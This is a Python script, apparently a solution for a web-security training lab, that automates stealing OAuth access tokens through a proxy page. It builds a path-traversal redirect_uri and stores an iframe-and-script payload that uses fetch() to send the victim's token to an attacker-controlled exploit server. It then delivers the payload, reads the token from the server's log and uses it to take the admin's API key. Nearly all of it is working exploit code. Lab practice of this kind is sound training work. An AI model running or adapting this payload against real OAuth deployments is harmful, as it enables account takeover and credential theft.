# python oauth2_solution_5.py -t https://0a6300cc04b4c6ae806453160004000f.web-security-academy.net/ -u wiener -p peter -es https://exploit-0a56000c04dfc68f80d852fd01c10047.exploit-server.net/ --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import urllib.parse
import sys
import time
from urllib.parse import urlparse, parse_qs


class OAuth2Exploit:
    def __init__(self, target_url, username, password, exploit_server, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.exploit_server = exploit_server.rstrip('/')

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
    
    def logout(self, follow_redirects=False):
        url = f"{self.url}/logout"
        
        respone_logout = self.session.get(url=url, follow_redirects=follow_redirects)
        return respone_logout

    def my_account(self, follow_redirects=False):
        my_account_url = f"{self.url}/my-account"
        response = self.session.get(url=my_account_url, follow_redirects=follow_redirects)
        return response

    def send_request_get(self, url, headers=None, follow_redirects=False):
        response = self.session.get(url=url, headers=headers, follow_redirects=follow_redirects)
        return response

    def send_request_post(self, url, data=None, headers=None, follow_redirects=False):
        response = self.session.post(url=url, data=data, headers=headers, follow_redirects=follow_redirects)
        return response

    def action_payload_exploit_server(self, formAction, payload=None, follow_redirects=False):
        url = self.exploit_server

        data = {
            "urlIsHttps": "on",
            "responseFile": "/exploit",
            "responseHead": "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8",
            "responseBody": payload,
            "formAction": formAction,
        }

        respone = self.session.post(url=url, data=data, follow_redirects=follow_redirects)
        return respone


def main():
    parser = argparse.ArgumentParser(description="Lab: Stealing OAuth access tokens via a proxy page")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("-es", "--exploit-server", required=True, help="Attacker server URL (e.g. http://exploit-xxx.exploit-server.net/exploit)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = OAuth2Exploit(args.target, args.username, args.password, args.exploit_server, args.proxy)

    # Step 1: Lấy URL OAuth2 init
    print("\n[*] Step 1: Login và lấy URL OAuth2 init")
    response_my_account = exploit_bot.my_account(follow_redirects=True)
    
    url_step_1 = re.findall(r"(?<=\<meta\shttp\-equiv\=refresh\scontent\=\'3\;url\=).*(?=\')", response_my_account.text)
    if not url_step_1:
        print(f"[!] Failed to get URL OAuth2 init!")
        sys.exit(1)
    print(f"[!] DEBUG URL step 1: {url_step_1[0]}")
    
    oauth_domain = re.findall(r"(?<=https:\/\/).*?(?=\/)", urllib.parse.unquote_plus(url_step_1[0]))
    oauth_url = f"https://{oauth_domain[0]}"
    print(f"[+] OAuth domain: {oauth_domain[0]}")
    print(f"[+] OAuth URL: {oauth_url}")
    parsed_url = urlparse(url_step_1[0])
    query_params = parse_qs(parsed_url.query)

    client_id = query_params.get('client_id', [None])[0]
    redirect_uri = query_params.get('redirect_uri', [None])[0]
    response_type = query_params.get('response_type', [None])[0]
    scope = query_params.get('scope', [None])[0]
    nonce = query_params.get('nonce', [None])[0]

    print(f"client_id: {client_id}")
    print(f"redirect_uri: {redirect_uri}")
    print(f"response_type: {response_type}")
    print(f"scope: {scope}")
    print(f"nonce: {nonce}")

    # Step 2 & 3 & 4: Có thể bỏ qua vì ta sẽ dùng payload trực tiếp cho victim
    # Tuy nhiên, để giữ code base, ta vẫn có thể chạy qua các bước này (không bắt buộc)
    
    # Step 5: Store payload
    print("\n[*] Step 5: Tạo và store payload lên Exploit Server")
    
    # Tạo redirect_uri độc hại trỏ đến trang proxy comment-form
    # Sử dụng path traversal để loại bỏ /oauth-callback
    # Xoá bỏ fragment #postId=10 để trang proxy hoạt động
    malicious_redirect_uri = (
        f"{redirect_uri}/../../../post/comment/comment-form"
    )
    
    # Xây dựng URL OAuth2 đầy đủ với redirect_uri độc hại
    oauth_auth_url = (
        f"{oauth_url}/auth?"
        f"client_id={client_id}"
        f"&redirect_uri={urllib.parse.quote(malicious_redirect_uri, safe='')}"
        f"&response_type={response_type}"
        f"&nonce={nonce}"
        f"&scope={urllib.parse.quote(scope, safe='')}"
    )

    # Payload gồm iframe và script lắng nghe message
    payload = f'''
    <iframe src="{oauth_auth_url}"></iframe>
    <script>
        window.addEventListener('message', function(e) {{
            fetch("/" + encodeURIComponent(e.data.data))
        }}, false)
    </script>
    '''
    
    print(f"[+] Payload:\n{payload}")
    exploit_bot.action_payload_exploit_server(payload=payload, formAction="STORE", follow_redirects=True)
    print("[+] Payload stored successfully.")

    # Step 6: Send payload to victim
    print("\n[*] Step 6: Gửi payload đến victim")
    exploit_bot.action_payload_exploit_server(payload=payload, formAction="DELIVER_TO_VICTIM", follow_redirects=True)
    print("[+] Payload delivered to victim. Waiting for victim to visit...")

    # Step 7: Check log exploit server
    print("\n[*] Step 7: Kiểm tra Access Log của Exploit Server")
    response_log = exploit_bot.action_payload_exploit_server(payload=payload, formAction="ACCESS_LOG", follow_redirects=True)
    print(f"[+] Access Log:\n{response_log.text}")
    
    decoded_log = urllib.parse.unquote(response_log.text)
    
    # Trích xuất access_token
    access_token_match = re.findall(r"access_token=([^&\s]+)", decoded_log)
    if not access_token_match:
        print("[!] Failed to get access_token from log!")
        sys.exit(1)
    token = access_token_match[-1]
    print(f"[+] Access token: {token}")

    # Step 8: Gọi /me để lấy API key
    print("\n[*] Step 8: Gọi /me để lấy thông tin admin và API key")
    me_url = f"{oauth_url}/me"
    headers = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json"
    }
    response_me = exploit_bot.send_request_get(url=me_url, headers=headers, follow_redirects=False)
    print(f"[+] /me response: {response_me.text}")
    
    apikey_match = re.search(r'"apikey":"([^"]+)"', response_me.text)
    if not apikey_match:
        print("[!] Failed to find apikey in /me response!")
        sys.exit(1)
    apikey = apikey_match.group(1)
    print(f"[+] API key: {apikey}")

    # Step 9: Submit API key
    print("\n[*] Step 9: Submit API key để hoàn thành lab")
    submit_url = f"{exploit_bot.url}/submitSolution"
    data = {"answer": apikey}
    response_submit = exploit_bot.session.post(
        url=submit_url,
        data=data,
        follow_redirects=True
    )
    print(f"[+] Submit response status: {response_submit.status_code}")
    if "Congratulations" in response_submit.text or response_submit.status_code == 200:
        print("[+] Lab solved!")
    else:
        print("[-] Failed to solve lab. Check the response.")

if __name__ == "__main__":
    main()